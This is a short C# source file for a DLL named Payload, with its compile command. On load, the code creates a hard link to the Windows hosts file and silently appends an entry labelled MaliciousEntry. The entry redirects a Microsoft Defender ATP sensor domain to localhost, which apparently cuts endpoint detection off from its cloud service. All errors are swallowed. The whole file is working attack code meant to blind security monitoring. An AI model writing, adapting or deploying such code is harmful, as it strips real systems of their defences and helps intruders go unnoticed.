// install_hardlink.cs
// Compile: C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /target:library /platform:x64 /out:.\payload\install_hardlink.dll .\payload\install_hardlink.cs

using System;
using System.IO;
using System.Runtime.InteropServices;

public class Payload
{
    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern bool CreateHardLink(
        string lpFileName,
        string lpExistingFileName,
        IntPtr lpSecurityAttributes);

    private const string HostsPath = @"C:\Windows\System32\drivers\etc\hosts";
    private const string HostsLink = @"C:\Windows\System32\drivers\etc\links";  // Your updated path
    private const string MaliciousEntry = "127.0.0.1 redbear96sensorapi.atp.azure.com";

    // Static constructor = runs automatically on DLL load (PROCESS_ATTACH equivalent)
    static Payload()
    {
        try
        {
            bool hardLinkCreated = false;

            if (!File.Exists(HostsLink))
            {
                hardLinkCreated = CreateHardLink(HostsLink, HostsPath, IntPtr.Zero);
            }
            else
            {
                try
                {
                    FileInfo orig = new FileInfo(HostsPath);
                    FileInfo link = new FileInfo(HostsLink);
                    if (orig.Length == link.Length)
                    {
                        hardLinkCreated = true;
                    }
                }
                catch { }
            }

            string targetPath = hardLinkCreated ? HostsLink : HostsPath;

            string entry = MaliciousEntry.Trim() + "\r\n";

            string currentContent = File.ReadAllText(targetPath);
            if (!currentContent.Contains("redbear96sensorapi.atp.azure.com"))
            {
                File.AppendAllText(targetPath, entry);
            }
        }
        catch { /* silent */ }
    }
}